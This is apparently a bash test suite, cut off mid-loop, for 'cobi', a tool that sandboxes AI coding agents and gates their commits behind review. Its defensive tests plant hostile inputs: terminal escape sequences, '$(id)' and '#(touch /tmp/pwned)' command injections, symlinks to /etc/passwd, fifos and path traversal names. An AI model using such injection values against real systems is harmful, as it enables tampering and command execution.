#!/usr/bin/env bash
# shellcheck disable=SC2016,SC2034  # check() evals its single-quoted argument
# All checks of this repo, without coi/Incus: shellcheck, gofmt, go vet, go test, and a self-check of bin/cobi: input validation, clone setup, diff/apply, rm guards.
set -euo pipefail
exec < /dev/null   # cobi asks some questions on stdin: no answer is no
R=$(cd "$(dirname "$0")" && pwd)
tmp=$(mktemp -d); trap 'rm -rf "$tmp"' EXIT

# Static checks first, they take seconds. All of CI is in this file, so a run by you, an agent or cobi's tester is the same.
mapfile -t box < <(grep -d skip -lE '^#(!/bin/(ba)?sh| shellcheck shell=)' "$R"/box/*)
(cd "$R" && shellcheck bin/cobi lib/*.sh coi/build.sh "${box[@]}") || { echo "FAIL: shellcheck"; exit 1; }
unformatted=$(cd "$R" && gofmt -l cmd)
[[ -z $unformatted ]] || { echo "FAIL: gofmt: $unformatted"; exit 1; }
(cd "$R" && go vet ./...) || { echo "FAIL: go vet"; exit 1; }

export TMUX_TMPDIR=$tmp   # never your real cobi tmux server
export COBI_PROJECTS=$tmp/ws COBI_STATE=$tmp/state COBI_NO_COI=1 GIT_CONFIG_GLOBAL=$tmp/gitconfig
export COBI_START_WAIT=1 COBI_START_SETTLE=0   # a hand-over waits this long for an agent it started
# No sounds and no desktop pop-ups from the notifications of the commands under test.
mkdir -p "$tmp/quiet"; for c in pw-play paplay notify-send; do printf '#!/bin/sh\n' > "$tmp/quiet/$c"; chmod +x "$tmp/quiet/$c"; done
export PATH=$tmp/quiet:$PATH
git config --global user.name test; git config --global user.email test@example.com
git config --global init.defaultBranch main

cobi() { "$R/bin/cobi" "$@"; }
ok() { echo "ok - $*"; }
refused() { if "$@" >/dev/null 2>&1; then echo "FAIL, not refused: $*"; exit 1; fi; ok "refused: $*"; }
check() { if eval "$1"; then ok "$2"; else echo "FAIL: $2"; exit 1; fi; }

git init -q --bare "$tmp/origin.git"
mkdir -p "$COBI_PROJECTS"
git clone -q "$tmp/origin.git" "$COBI_PROJECTS/proj" 2>/dev/null
cd "$COBI_PROJECTS/proj"
echo a > f; git add f; git commit -qm init; git push -q origin main; git remote set-head origin -a >/dev/null

(cd "$tmp" && refused cobi new z)
refused cobi new ../x
refused cobi new 'x/../..'
refused cobi new x -bad
refused cobi new x main
refused cobi rm '../../..' --force

cobi new t1 >/dev/null
C=$COBI_STATE/tasks/proj/t1/clone
check '[[ $(git -C "$C" branch --show-current) == ai/t1 ]]' "clone on ai/t1"
check '[[ -z $(git -C "$C" remote) ]]' "clone has no remotes"
check '[[ $(git -C "$C" config user.name) == "cobi agent" ]]' "agent commits do not carry your name"
check '[[ -f $COBI_STATE/tasks/proj/t1/meta && ! -e $C/meta ]]' "meta outside the mounted clone"
check '[[ -z $(git -C "$C" status --porcelain) ]]' "hooks file and .task/ are excluded"
key="$(git -C "$C" rev-parse HEAD) $(git -C "$C" status --porcelain -uno | sha256sum | cut -c1-16)"
check '[[ $(cat "$C/.task/reviewed") == "$key" ]]' "untouched clone counts as reviewed (same key as box/review-gate)"
refused cobi new t1

# A setup that fails half way (a shallow project: its base commit has no parents here) leaves no half task behind.
git init -q "$tmp/o2"; git -C "$tmp/o2" commit -q --allow-empty -m one; git -C "$tmp/o2" commit -q --allow-empty -m two
git clone -q --depth 1 "file://$tmp/o2" "$COBI_PROJECTS/shallow" 2>/dev/null
(cd "$COBI_PROJECTS/shallow" && refused "$R/bin/cobi" new s1)
check '[[ ! -e $COBI_STATE/tasks/shallow/s1 ]]' "a failed new leaves nothing that blocks a retry"

echo b >> "$C/f"; git -C "$C" commit -qam one          # agent commit
refused cobi rm t1
refused cobi apply t1                                    # on main
git switch -qc feature
printf 'Add b\n\nŻółw\033]0;pwned\007\n' > "$C/.task/commit-msg"
cobi apply t1 >/dev/null
check '[[ $(git diff --cached --name-only) == f && $(git rev-list --count HEAD) == 1 ]]' "apply stages, never commits"
GIT_EDITOR=true git commit -q
check '[[ $(git log -1 --format=%B) == $'"'"'Add b\n\nŻółw]0;pwned'"'"' ]]' "git commit offers the agent's message, control characters removed"

echo c >> "$C/f"; git -C "$C" commit -qam two; rm "$C/.task/commit-msg"
cobi apply t1 >/dev/null
check '[[ $(git diff --cached) == *+c* && $(git diff --cached) != *+b* ]]' "second apply takes only new commit"
check '[[ $(cat .git/MERGE_MSG) == two ]]' "without the agent's message: the new commits' messages"
git commit -qm mine2
check '[[ ! -e .git/MERGE_MSG ]]' "the proposal does not leak into the next commit"

echo try > "$C/t"; git -C "$C" add t; git -C "$C" commit -qm t
before=$(git rev-parse refs/task/proj/t1/applied)
check '[[ $(cobi try t1 cat t) == *passed* && $(git branch --show-current) == feature ]]' "try runs a command on the agent's code, then goes back"
cobi try t1 sh -c 'exit 3' </dev/null >/dev/null 2>&1 && rc=0 || rc=$?
check '[[ $rc == 3 && $(git branch --show-current) == feature ]]' "try returns the command's exit code, goes back after a failure"
check '[[ $(cobi try t1 </dev/null) == *"back on"* && $(git branch --show-current) == feature ]]' "try without a command goes back too"
refused cobi try t1 sh -c 'echo x >> t'                  # a file only the agent has was changed: not thrown away
check '[[ -z $(git branch --show-current) && $(cat t) == *x ]]' "changes made while testing are kept"
git restore .; refused cobi apply t1                     # still on the agent's code
git switch -qc trap; refused cobi apply t1               # a branch created there contains the agent's commits
eval "$(cobi apply t1 2>&1 | grep '^  git ')" 2>/dev/null
check '[[ $(git rev-parse HEAD) == $(git rev-parse origin/main) ]] && cobi apply t1 >/dev/null && git diff --cached --quiet refs/task/proj/t1/agent' "apply explains how to take them off; then it works"
git reset -q --hard; git update-ref refs/task/proj/t1/applied "$before"
git switch -q feature; git branch -qD trap
check '[[ ! -e t && -z $(git status --porcelain) && $(git rev-parse refs/task/proj/t1/applied) == "$before" ]]' "try accepts nothing"
echo dirty > f; refused cobi try t1; git checkout -q f

echo 'all:' > "$C/Makefile"; ln -s /etc/passwd "$C/link"; mkdir -p "$C/tests"; echo 'import os' > "$C/tests/conftest.py"
git -C "$C" add -A; git -C "$C" commit -qm risky
out=$(cobi diff t1)
esc=$'\e'
check '[[ $out != *"$esc"* && $(cobi diff t1 --color) == *"$esc["*"m"* ]]' "diff is colored into a pipe only when asked"
refused cobi diff t1 --nope
warn=$(sed -n '/review carefully/,/^$/p' <<< "$out")
check '[[ $warn == *Makefile* && $warn == *120000* && $warn == *tests/conftest.py* ]]' "diff flags risky files (also ones test runners run by themselves) and symlink"
refused cobi try t1 touch ran </dev/null                 # risky files: asks first
check '[[ ! -e ran ]]' "try does not run the command without a yes"
echo dirty > f
refused cobi apply t1                                    # dirty tree
git checkout -q f
cobi apply t1 >/dev/null; git commit -qm mine3

printf '1\n2\n3\n4\n5\n' > "$C/g"; git -C "$C" add g; git -C "$C" commit -qm g
cobi apply t1 >/dev/null; git commit -qm mine4
sed -i 's/^1$/1mine/' g; git commit -qam myedit                  # my own fix after an apply
sed -i 's/^3$/3agent/' "$C/g"; git -C "$C" commit -qam near
cobi apply t1 >/dev/null
check '[[ $(git diff --cached) == *+3agent* && $(cat g) == *1mine* ]]' "apply merges around my own edits (3-way)"
git commit -qm mine5
sed -i 's/^5$/5mine/' g; git commit -qam myedit2
sed -i 's/^5$/5agent/' "$C/g"; git -C "$C" commit -qam clash
before=$(git rev-parse refs/task/proj/t1/applied); head=$(git rev-parse HEAD)
refused cobi apply t1                                    # real conflict
check '[[ $(git rev-parse refs/task/proj/t1/applied) == "$before" && $(git rev-parse HEAD) == "$head" && -z $(git status --porcelain) && ! -e .git/MERGE_MSG ]] && ! git rev-parse -q --verify refs/task/proj/t1/pending >/dev/null' "a real conflict changes no file, no index, no ref"
out=$(cobi apply t1 2>&1 || true)
check '[[ $out == *"would conflict in:"*"  g"* && $out == *"cobi apply t1 applies cleanly"* && $out == *"cobi apply t1 --here"*"--resolved"* && $out == *"did not start"* ]]' "a real conflict lists the files, hands the branch over (no agent here to start) and says --here is the other way"
refused cobi apply t1 --here                             # the old way
check '[[ $(git rev-parse refs/task/proj/t1/applied) == "$before" && -n $(git diff --name-only --diff-filter=U) ]]' "--here keeps the applied ref and leaves markers"
refused cobi apply t1 --resolved                         # unmerged paths left
refused cobi rm t1                                       # conflicted work not applied yet
git add g                                                # clears the unmerged state, the markers stay
out=$(cobi apply t1 --resolved 2>&1 || true)
check '[[ $out == *"conflict markers are still in:"*"  g"* && $(git rev-parse refs/task/proj/t1/applied) == "$before" ]] && git rev-parse -q --verify refs/task/proj/t1/pending >/dev/null' "--resolved refuses a staged file with markers, and names it"
printf '1mine\n2\n3agent\n4\n5both\n<<<<<<< x\n' > g; git add g; printf '1mine\n2\n3agent\n4\n5both\n' > g
refused cobi apply t1 --resolved                         # markers in the index only
printf '1mine\n2\n3agent\n4\n5both\n' > g; git add g
cobi apply t1 --resolved >/dev/null; git commit -qm mine6
check '[[ $(cobi apply t1) == *"nothing new"* ]]' "--resolved marks the conflicted work as applied"
refused cobi apply t1 --resolved                         # nothing pending any more

printf '{"state":"needs_input","ts":%s}' "$(date +%s)" > "$C/.task/status.json"
check '[[ $(cobi ls) == *needs_input* ]]' "ls shows hook state"
out=$(timeout 2 "$R/bin/cobi" watch </dev/null 2>&1 | head -c 4000 || true)
check '[[ $out == *stopped* && $out == *t1* && $out == *"ai/t1"* ]]' "watch lists the task"
t1box=coi-$(printf %s "$C" | sha256sum | cut -c1-8)-1
mkdir -p "$tmp/fake"; printf '#!/bin/sh\necho %s\n' "'[{\"name\":\"$t1box\",\"status\":\"Running\",\"last_used_at\":\"$(date -u +%FT%T).5Z\"}]'" > "$tmp/fake/incus"
chmod +x "$tmp/fake/incus"
printf '{"state":"idle","ts":%s}' "$(( $(date +%s) - 60 ))" > "$C/.task/status.json"
check '[[ $(PATH=$tmp/fake:$PATH cobi ls) == *gone*RUNNING* ]]' "ls: a container restarted after the last hook has no agent"
printf '{"state":"idle","ts":%s}' "$(( $(date +%s) + 60 ))" > "$C/.task/status.json"
check '[[ $(PATH=$tmp/fake:$PATH cobi ls) == *idle*RUNNING* ]]' "ls: a hook after the start keeps its state"
printf '{"state":"\\u001b]0;pwned\\u0007"}' > "$C/.task/status.json"
check '[[ $(cobi ls) != *pwned* && $(cobi ls) == *"?"* ]]' "ls never prints agent-written text"
rm "$C/.task/status.json"; ln -s /etc/passwd "$C/.task/status.json"
check '[[ $(cobi ls) != *root* ]]' "ls ignores a symlinked status file"
rm "$C/.task/status.json"; mkfifo "$C/.task/status.json" "$C/.task/verdict.json"
check '[[ $(timeout 5 "$R/bin/cobi" ls --json) == *t1* ]]' "ls does not wait on a fifo the agent planted"
rm "$C/.task/verdict.json"
rm "$C/.task/status.json"; printf '{"state":"idle","ts":"08"}' > "$C/.task/status.json"
check '[[ $(cobi ls) == *idle* ]]' "ls survives a timestamp with a leading zero"
rm "$C/.task/status.json"; ln -s /etc/passwd "$C/.task/status.json"

printf '{"h":42.3,"hr":%s,"d":95,"ts":%s}' "$(( $(date +%s) + 3700 ))" "$(date +%s)" > "$C/.task/limits.json"
out=$(cobi limits)
check '[[ $out == *"5h #[fg=#e8e6e3]42%"* && $out == *"#[fg=#b3412f]95%"* && $out == *"↻1h1"* ]]' "limits: 5h/7d with reset time and colors"
printf '{"h":"#(touch /tmp/pwned)","hr":"x","d":"1;rm","ts":%s}' "$(date +%s)" > "$C/.task/limits.json"
check '[[ -z $(cobi limits) ]]' "limits never prints agent-written text"

out=$(printf '%s\n' 'not json' '{"type":"assistant","message":{"content":[{"type":"text","text":"hi\u001b]0;pwned\u0007"},{"type":"tool_use","name":"Bash","input":{"command":"git log"}}]}}' \
  '{"type":"user","message":{"content":[{"type":"tool_result","content":"a\nb\nc\nd\ne"}]}}' '{"type":"user","message":{"content":"text"}}' | jq -Rr -f "$R/lib/senior-view.jq")
check '[[ $out == *"hi]0;pwned"* && $out == *"git log"* && $out == *"+1 lines"* ]]' "senior view renders steps, drops control characters"

# box/review-gate counts every reviewer run. It works in /workspace: a copy pointed at a folder of ours.
RG=$tmp/rg; git init -q "$RG"; mkdir "$RG/.task"
sed -e "s#cd /workspace#cd $RG#" -e "s#/opt/task/status-hook#true#" "$R/box/review-gate" > "$tmp/review-gate"
ran() { printf '{"agent_type":"%s","last_assistant_message":"%s"}' "$1" "${2-Verdict: Ship}" | sh "$tmp/review-gate" verdict; }
ran reviewer; ran reviewer ''; ran Explore
check '[[ $(cat "$RG/.task/reviews") == 2 ]]' "review-gate counts reviewer runs, also one without a report, and no other subagent's"
for bad in 'x[$(id)]' 08 123456; do echo "$bad" > "$RG/.task/reviews"; ran reviewer; check '[[ $(cat "$RG/.task/reviews") == 1 ]]' "review-gate starts over from a bad count: $bad"; done
git -C "$RG" commit -q --allow-empty -m v
shipped() { ran reviewer "$1"; jq -r .ship "$RG/.task/verdict.json"; }
for v in 'Verdict: Ship' 'Verdict: Ship.' '**Verdict: Ship.**' '**Verdict:** Ship.' 'Looks good. Ship.' 'Looks good. Ship.\nVerdict: Ship.' 'Verdict: Ship. Fix 1 when convenient.' 'Verdict: fix 1 first.\nfixed\nVerdict: Ship.'; do
  check '[[ $(shipped "$v") == true ]]' "review-gate: a Ship: $v"
done
for v in 'Verdict: Ship after fixing 1. It is a one-line fix' 'Verdict: Ship, unless NaN can reach it.' 'Verdict: Ship once 2 is in' 'Verdict: fix 1 first (the rest is ready to ship).' 'Verdict: not Ship' 'Looks good. Ship.\nVerdict: fix 1 first.' 'Shipping it'; do
  check '[[ $(shipped "$v") == false ]]' "review-gate: no Ship: $v"
done
# A docs-only merge cobi asked for passes without the reviewer; a merge with code edited by hand does not.
gate() { (cd "$RG" && sh "$tmp/review-gate" "$@"); }
(cd "$RG" && printf 'a\nb\nc\nd\ne\nf\ng\nh\n' > code.go && echo doc > README.md && git add code.go README.md && git commit -qm base \
  && git switch -qc side && echo maindoc > README.md && sed -i 's/^h$/H/' code.go && git commit -qam side \
  && git switch -q - && echo agentdoc > README.md && sed -i 's/^a$/A/' code.go && git commit -qam agent)
side=$(git -C "$RG" rev-parse side); agent=$(git -C "$RG" rev-parse HEAD)
merge_docs() {   # $1: also edit code by hand in the merge
  git -C "$RG" reset -q --hard "$agent"; echo "$agent x" > "$RG/.task/reviewed"
  printf '{"prompt":"Docs-only merge (from cobi) of %s: merge it"}' "$side" | gate reset
  git -C "$RG" merge -q side >/dev/null 2>&1 || true
  echo both > "$RG/README.md"; [[ -z ${1:-} ]] || echo sneaky >> "$RG/code.go"
  git -C "$RG" commit -qam merge
}
merge_docs; out=$(echo '{}' | gate)
check '[[ $out != *block* && $(cut -d" " -f1 "$RG/.task/reviewed") == $(git -C "$RG" rev-parse HEAD) && ! -e $RG/.task/docs-merge ]]' "review-gate: a docs-only merge needs no reviewer"
merge_docs code; out=$(echo '{}' | gate)
check '[[ $out == *'"'"'"decision":"block"'"'"'* ]]' "review-gate: code edited by hand in that merge gets the reviewer"
rm -f "$RG/.task/gated"

# Senior review with a stand-in coi: reports what the fresh clone looks like, then a verdict.
mkdir -p "$tmp/bin"; cat > "$tmp/bin/coi" <<'EOF'
#!/usr/bin/env bash
[[ $1 == run && $2 == -w ]] || exit 2
S=$3; D0=$(dirname "$S"); stat -c %.9Y "$D0/senior.lock/pid" > "$D0/lock-mtime"; sleep 0.3
{ echo "branch=$(git -C "$S" branch --show-current) remotes=$(git -C "$S" remote | wc -l) main=$(git -C "$S" rev-parse main) head=$(git -C "$S" rev-parse HEAD) hooks=$(test -e "$S/.claude" && echo yes || echo no)"
echo "${FAKE_VERDICT:-SENIOR VERDICT: LGTM}"; } | jq -Rsc '{type: "result", result: .}'
EOF
chmod +x "$tmp/bin/coi"
T1=$COBI_STATE/tasks/proj/t1; echo 6 > "$T1/test-auto"   # the tester has had its runs: it does not hold the senior back here
tip=$(git -C "$C" rev-parse HEAD); base=$(git rev-parse origin/main)
PATH=$tmp/bin:$PATH cobi senior t1 >/dev/null
check '[[ $(head -1 "$T1/senior.md") == "branch=ai/t1 remotes=0 main=$base head=$tip hooks=no" ]]' "senior gets a fresh clone: agent tip, base as main, no remotes, no agent files"
check '[[ $(stat -c %.9Y "$T1/senior-ok") == $(cat "$T1/lock-mtime") && $(stat -c %.9Y "$T1/senior-ok") != $(stat -c %.9Y "$T1/senior") ]]' "senior LGTM: its pass is dated from the start of the run, not the end (a request during the run is newer)"
check '[[ $(cat "$T1/senior") == "$tip 0" && $(cat "$T1/senior-ok") == "$tip" && ! -e $T1/senior-clone && ! -e $T1/senior.lock ]]' "senior LGTM recorded (and as a pass of that commit), clone and lock cleaned up"
printf '{"sha":"%s","ship":true}' "$tip" > "$C/.task/verdict.json"
check '[[ -z $(PATH=$tmp/bin:$PATH cobi senior t1 --auto) && $(cat "$T1/senior-runs") == 1 ]]' "auto senior skips a commit it already reviewed, and only a run is counted"
printf '#!/bin/sh\nexit 1\n' > "$tmp/bin/coi.dead"; printf '#!/bin/sh\necho %s\nexit 1\n' "'{\"type\":\"system\",\"subtype\":\"init\"}'" > "$tmp/bin/coi.limit"
printf '#!/bin/sh\necho %s\nexit 1\n' "'{\"type\":\"assistant\",\"message\":{\"content\":[{\"type\":\"tool_use\"}]}}'" > "$tmp/bin/coi.died"
mv "$tmp/bin/coi" "$tmp/bin/coi.ok"
cp "$tmp/bin/coi.dead" "$tmp/bin/coi"; chmod +x "$tmp/bin/coi"; PATH=$tmp/bin:$PATH refused cobi senior t1
check '[[ $(cat "$T1/senior-runs") == 1 ]]' "a senior that never started is not counted"
cp "$tmp/bin/coi.limit" "$tmp/bin/coi"; PATH=$tmp/bin:$PATH refused cobi senior t1
check '[[ $(cat "$T1/senior-runs") == 1 ]]' "a senior that failed before its first tool call is not counted"
cp "$tmp/bin/coi.died" "$tmp/bin/coi"; PATH=$tmp/bin:$PATH refused cobi senior t1
check '[[ $(cat "$T1/senior-runs") == 2 ]]' "a senior that failed half way is counted"
mv "$tmp/bin/coi.ok" "$tmp/bin/coi"
echo d >> "$C/f"; git -C "$C" commit -qam more; tip=$(git -C "$C" rev-parse HEAD)
check '[[ -z $(PATH=$tmp/bin:$PATH cobi senior t1 --auto) ]]' "auto senior waits for the reviewer's Ship on the new commit"
printf '{"sha":"%s","ship":true}' "$tip" > "$C/.task/verdict.json"; echo "x 3" > "$T1/senior"
check '[[ -z $(PATH=$tmp/bin:$PATH cobi senior t1 --auto) ]]' "auto senior stops after SENIOR_ROUNDS rounds of notes and the check of the last answer"
touch -d '1 minute' "$C/.task/asked"
check '[[ $(PATH=$tmp/bin:$PATH cobi senior t1 --auto) == *LGTM* ]]' "a new message from the user starts a new count of rounds"
rm "$C/.task/asked"; echo "x 1" > "$T1/senior"
PATH=$tmp/bin:$PATH FAKE_VERDICT="SENIOR VERDICT: CHANGES" refused cobi senior t1 --auto   # no agent here to send the notes to
check '[[ $(cat "$T1/senior") == "$tip 2" && ! -e $T1/senior-ok ]]' "last round is counted, its notes are sent too, and the pass is gone"
check '[[ $(cat "$T1/senior-verdict") == "CHANGES $tip" && $(cobi ls --json | jq -c ".tasks[] | select(.id == \"t1\") | [.senior_verdict, .senior_sha]") == "[\"changes\",\"$tip\"]" ]]' "ls --json: what the senior last said, and on which commit"
# The answer to the last notes is checked once more, with the notes in the prompt; then nobody but you.
noted=$tip; echo 'NOTE-ONE: fix & this \1 @TESTS@' > "$T1/senior.md"
echo d2 >> "$C/f"; git -C "$C" commit -qam answer; tip=$(git -C "$C" rev-parse HEAD)
printf '{"sha":"%s","ship":true}' "$tip" > "$C/.task/verdict.json"
cp "$T1/senior" "$tmp/senior.was"; cp "$T1/senior.md" "$tmp/notes.was"
out=$(PATH=$tmp/bin:$PATH FAKE_VERDICT="SENIOR VERDICT: CHANGES" cobi senior t1 --auto 2>&1)   # no agent here: sending would fail
check '[[ $out == *"senior check of proj/t1"*"${noted:0:9}"* && $out == *"not sent to the agent"* && $(cat "$T1/senior") == "$tip 3" ]]' "senior check: still notes after the last round: you are told, the agent gets nothing more"
check '[[ $(<"$T1/senior-prompt.md") == *"git diff $noted..HEAD"*"Your notes were:"*"NOTE-ONE: fix & this \1 @TESTS@" && $(<"$T1/senior-prompt.md") != *@LAST@* && $(<"$T1/senior-prompt.md") != *@BRANCH@* ]]' "senior check: the prompt has the notes and the commit they were about"
cp "$tmp/senior.was" "$T1/senior"; cp "$tmp/notes.was" "$T1/senior.md"
check '[[ $(PATH=$tmp/bin:$PATH cobi senior t1 --auto) == *"senior check"*LGTM* && $(cat "$T1/senior") == "$tip 0" && $(cat "$T1/senior-verdict") == "LGTM $tip" ]]' "senior check: LGTM is a pass"
echo "x 1" > "$T1/senior"; auto=$(cat "$T1/senior-auto"); echo 6 > "$T1/senior-auto"
check '[[ -z $(PATH=$tmp/bin:$PATH cobi senior t1 --auto) ]]' "auto senior stops after SENIOR_AUTO_MAX runs, whatever the agent writes"
echo "$auto" > "$T1/senior-auto"
check '[[ $(PATH=$tmp/bin:$PATH cobi senior t1 --auto) == *LGTM* && $(cat "$T1/senior") == "$tip 0" && $(cat "$T1/senior-auto") == $((auto + 1)) ]]' "auto senior runs when due, and is counted"
old=$tip; echo e >> "$C/f"; git -C "$C" commit -qam unreviewed; tip=$(git -C "$C" rev-parse HEAD)
echo "x 0" > "$T1/senior"; printf '{"sha":"%s","ship":true}' "$old" > "$C/.task/verdict.json"   # Ship, then one more commit
due() { T=$T1 D=$C SENIOR_AUTO_MAX=6 SENIOR_ROUNDS=2 TEST_AUTO_MAX=6 bash -c '. "$1/lib/core.sh"; . "$1/lib/senior.sh"; . "$1/lib/tester.sh"; senior_due' _ "$R"; }
check 'due' "a Ship on an older commit looks due before the senior checks the tip"
PATH=$tmp/bin:$PATH cobi senior t1 --auto >/dev/null 2>&1   # no agent here to ask for the review
check '! due && [[ $(cat "$T1/senior-unreviewed") == "$old" && $(cat "$T1/senior") == "x 0" ]]' "commits after the Ship: not due any more (no endless senior state), no senior run"
printf '{"sha":"%s","ship":true}' "$tip" > "$C/.task/verdict.json"
check '[[ $(PATH=$tmp/bin:$PATH cobi senior t1 --auto) == *LGTM* ]]' "the reviewer's Ship on the new tip starts the senior"
printf '{"sha":"$(id)","ship":true}' > "$C/.task/verdict.json"
check '[[ -z $(PATH=$tmp/bin:$PATH cobi senior t1 --auto) ]]' "auto senior ignores a malformed verdict"
# Tester (lib/tester.sh): the test command of a project, the run in a fresh container (a stand-in coi), the results,
# the trigger from watch and what goes back to the agent.
mkdir -p "$tmp/tbin"
cat > "$tmp/tbin/coi" <<'EOF'
#!/usr/bin/env bash
[[ $1 == run && $2 == -w && $4 == -- && $5 == bash && $6 == -c ]] || exit 2
echo "$3|$7" >> "$FAKE_LOG"
ended() { echo "cobi: the test command ended, exit $1"; exit "$1"; }   # tester_script prints it
echo "clone head=$(git -C "$3" rev-parse HEAD) branch=$(git -C "$3" branch --show-current) remotes=$(git -C "$3" remote | wc -l)"
case ${FAKE_TEST:-pass} in
  pass) echo "all good"; ended 0 ;;
  fail) echo "FAIL: one test"; ended 1 ;;
  slow) exec sleep 30 ;;
  timeout) echo "running..."; ended 124 ;;
  cut) echo "ok - half of the tests"; exit "${FAKE_CUT:-255}" ;;   # the container went away under the command
  noisy) printf 'start\033]0;pwned\007 red\xe2\x80\xae\n'; seq 1 300; head -c 500 /dev/zero | tr '\0' x; echo; ended 1 ;;
esac
EOF
# The agent is "running": what cobi say types into its tmux is kept in $FAKE_SAID.
cat > "$tmp/tbin/incus" <<'EOF'
#!/bin/sh
case "$*" in *load-buffer*) { cat; echo; echo '--END--'; } >> "$FAKE_SAID" ;; esac
exit 0
EOF
chmod +x "$tmp/tbin/coi" "$tmp/tbin/incus"
export FAKE_LOG=$tmp/coi-test.log FAKE_SAID=$tmp/said; : > "$FAKE_LOG"; : > "$FAKE_SAID"
tcobi() { PATH=$tmp/tbin:$PATH cobi "$@"; }

# The command: set by you (kept in cobi's state), else guessed from origin/main, in this order.
git init -q --bare "$tmp/tp.git"; git clone -q "$tmp/tp.git" "$COBI_PROJECTS/tp" 2>/dev/null
TP=$COBI_PROJECTS/tp
tpush() { git -C "$TP" add -A; git -C "$TP" commit -qm "$1"; git -C "$TP" push -q origin main; }
guess() { (cd "$TP" && cobi test --show); }
echo x > "$TP/README"; tpush readme; git -C "$TP" remote set-head origin -a >/dev/null
check '[[ $(guess) == *"no test command"*"cobi test --set"* ]]' "tester: nothing to guess from says how to set a command"
printf 'module x\n' > "$TP/go.mod"; tpush go
check '[[ $(guess) == *"go test ./..."*go.mod* ]]' "tester guesses go test from go.mod"
echo '{"scripts":{"build":"x"}}' > "$TP/package.json"; tpush pkg
check '[[ $(guess) == *"go test ./..."* ]]' "tester: a package.json without scripts.test does not count"
echo '{"scripts":{"test":"jest"}}' > "$TP/package.json"; tpush pkg2
check '[[ $(guess) == *"npm install && npm test"* ]]' "tester guesses npm test, after npm install in a clone with no node_modules"
echo '{}' > "$TP/package-lock.json"; tpush lock
check '[[ $(guess) == *"npm ci && npm test"* ]]' "tester: a lock file makes it npm ci"
printf '.PHONY: test\ntest-all:\n\ttrue\n' > "$TP/Makefile"; tpush make1
check '[[ $(guess) == *"npm ci"* ]]' "tester: a Makefile with no test: target does not count"
printf 'test: build\n\ttrue\n' > "$TP/Makefile"; tpush make2
check '[[ $(guess) == *"make test"*Makefile* ]]' "tester guesses make test, before npm and go"
echo 'true' > "$TP/test.sh"; tpush testsh1
check '[[ $(guess) == *"make test"* ]]' "tester: a test.sh that is not executable does not count"
git -C "$TP" update-index --chmod=+x test.sh; git -C "$TP" commit -qm exec; git -C "$TP" push -q origin main
check '[[ $(guess) == *"./test.sh"*"executable test.sh"* ]]' "tester guesses ./test.sh first"
echo 'echo mine' > "$TP/test.sh"   # not in origin/main: not used
cobi_tp() { (cd "$TP" && cobi "$@"); }
out=$(cobi_tp test --set 'make check'); check '[[ $(cobi_tp test --show) == *"make check"*"set with cobi test --set"* && $(cat "$COBI_STATE/test-commands/tp") == "make check" ]]' "tester: --set is used before any guess, and kept in cobi's state"
check '[[ -z $(git -C "$TP" status --porcelain | grep -v test.sh) ]] && ! git -C "$TP" ls-files | grep -q test-commands' "tester: --set writes nothing into the project"
(cd "$TP" && refused cobi test --set $'a\nb'); (cd "$TP" && refused cobi test --set "a$(printf '\033')b")
long=$(head -c 1001 /dev/zero | tr '\0' x); check '! cobi_tp test --set "$long" >/dev/null 2>&1' "tester: --set refuses a command of more than 1000 characters"
check '[[ $(cat "$COBI_STATE/test-commands/tp") == "make check" ]]' "tester: a command with a newline or a control character is refused, the old one stays"
cobi_tp test --set '' >/dev/null
check '[[ ! -e $COBI_STATE/test-commands/tp && $(cobi_tp test --show) == *"./test.sh"* ]]' "tester: --set '' clears it, the guess is back"
git -C "$TP" checkout -q test.sh
(cd "$tmp" && refused cobi test --show)
refused cobi test --set
(cd "$TP" && refused cobi test x1 --nope)

# A run: fresh clone of the agent's branch, the command in a container, the result next to the task.
cd "$TP"
cobi new x1 >/dev/null
X=$COBI_STATE/tasks/tp/x1; XC=$X/clone
echo a > "$XC/a"; git -C "$XC" add a; git -C "$XC" commit -qm a; xtip=$(git -C "$XC" rev-parse HEAD)
out=$(tcobi test x1)
check '[[ $out == *"result: pass (exit 0)"* && $out == *"all good"* && $out == *"clone head=$xtip branch=ai/x1 remotes=0"* ]]' "test: a fresh clone at the agent's tip, no remotes, and a pass"
check '[[ $(cut -d" " -f1,2,4 "$X/test-result") == "pass $xtip 0" && $(cut -d" " -f3 "$X/test-result") =~ ^[0-9]+$ ]]' "test: result, commit, time and exit code are written down"
check '[[ ! -e $X/test-clone && ! -e $X/test.lock && $(<"$X/test.log") == *"all good"* ]]' "test: clone and lock are gone, the log stays"
check '[[ $(tail -1 "$FAKE_LOG") == "$X/test-clone|"*"./test.sh"* && $(tail -1 "$FAKE_LOG") == *"/opt/go/bin"* ]]' "test: runs the guessed command with bash -c in the clone, with the Go of the agents"
check '[[ $(tcobi ls --json | jq -c ".tasks[] | select(.id == \"x1\") | [.test, .test_sha]") == "[\"pass\",\"$xtip\"]" ]]' "ls --json: test and test_sha"
check '[[ $(tcobi ls | grep -w x1) =~ pass\ +-$ ]]' "ls shows the result, and no conflicts as -"
FAKE_TEST=fail refused tcobi test x1
check '[[ $(cut -d" " -f1,2,4 "$X/test-result") == "fail $xtip 1" && $(tcobi ls --json | jq -r ".tasks[] | select(.id == \"x1\") | .test") == fail ]]' "test: a failing run is a fail, with its exit code"
FAKE_TEST=timeout COBI_TEST_MAX=0 refused tcobi test x1
check '[[ $(cut -d" " -f1,4 "$X/test-result") == "timeout 124" ]]' "test: exit 124 from coi (max_duration) is a timeout"
FAKE_TEST=timeout refused tcobi test x1
check '[[ $(cut -d" " -f1,4 "$X/test-result") == "fail 124" ]]' "test: exit 124 before the limit (the project's own timeout) is a fail, not a timeout"
FAKE_TEST=slow COBI_TEST_BACKSTOP=1 refused tcobi test x1
check '[[ $(cut -d" " -f1,4 "$X/test-result") == "timeout 124" && ! -e $X/test.lock ]]' "test: the host's backstop ends a run that coi did not, as a timeout"
# A run that was cut (the computer went down, the container was killed) says nothing: no red, no green.
was=$(cat "$X/test-result")
for code in 255 1 0; do
  out=$(FAKE_TEST=cut FAKE_CUT=$code tcobi test x1 2>&1) && rc=0 || rc=$?
  check '[[ $rc == 1 && $out == *"no result: the run was cut"* && $(cat "$X/test-result") == "$was" ]]' "test: a run cut before its command ended (exit $code) is no result"
done
# The real script in a real shell: the proof comes with every end of the command, not when the shell is killed.
script() { TCMD=$1 bash -c '. "$1/lib/tester.sh"; tester_script' _ "$R"; }
for c in 'true|0' "trap 'kill 0' EXIT; true|143" 'exit 3|3' 'false # comment|1' "echo 'a  \"b\"' | grep -q 'a  \"b\"'|0"; do
  out=$(bash -c "$(script "${c%|*}")") && rc=0 || rc=$?
